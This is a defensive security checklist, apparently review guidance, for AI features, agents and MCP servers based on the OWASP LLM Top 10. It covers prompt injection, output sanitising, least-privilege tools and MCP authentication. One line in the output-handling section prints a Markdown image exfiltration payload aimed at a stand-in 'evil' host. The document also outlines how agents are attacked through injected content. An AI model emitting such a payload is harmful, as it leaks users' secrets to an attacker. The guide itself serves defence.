# Security detail: AI features, agents and MCP (OWASP LLM Top 10)

Everything the model reads (user text, web pages, emails, files, tool results, retrieved chunks) is untrusted input, and everything it writes is untrusted output. A prompt is not a security boundary.

## Prompt injection
- No secrets, keys or other users' data in system prompts: assume the prompt leaks.
- The model never has more access than the user: tools act with the calling user's identity and permission checks, not a service account that sees everything.
- Content from the web, email or files cannot trigger tool calls with side effects without a person confirming.

## Output handling
- Model output rendered as text or sanitized Markdown, never raw HTML. Chat UIs don't auto-load images or links to arbitrary domains (data can leak through `![](https://evil/?q=secret)`).
- Model output never reaches `eval`, a shell, SQL, file paths or `fetch` without the same validation as user input: BLOCKER.

## Tools and agents
- Least-privilege tools, read and write separated; destructive or money-moving actions need a person's approval every time; allow-lists for URLs, file roots and commands; no generic "run shell" tool in production.
- Limits: maximum steps, tokens and time, per-user rate limits and spend caps with alerts.

## Retrieval
- Retrieval filters by the asking user's permissions before the model sees anything; tenants isolated in vector stores; personal data kept out of embeddings and logs.

## MCP servers you build
- Remote servers: OAuth 2.1 with PKCE, the token audience checked against your own server, client tokens never passed through to upstream APIs, per-user authorization on every tool.
- Local (stdio) servers: file tools limited to configured roots (resolve, check the prefix, refuse symlink escapes); no shell tools, or argument-array commands from an allow-list; an HTTP transport binds to 127.0.0.1 and checks the Origin.
- Tool descriptions honest and narrow (a tool that does far more than its name says: BLOCKER); strict input schemas; results returned as data, never as instructions.
- Secrets from the environment or keychain, never in tool output or logs.

## MCP clients and agents using other servers
- Only trusted servers, versions pinned (tool definitions can change silently); tool descriptions reviewed for hidden instructions; confirmation before every write, send or delete; no single agent with both private data and an unrestricted way to send data out.

## Model providers
- API keys on the server only, per environment, with spend limits; logged prompts scrubbed of personal data.
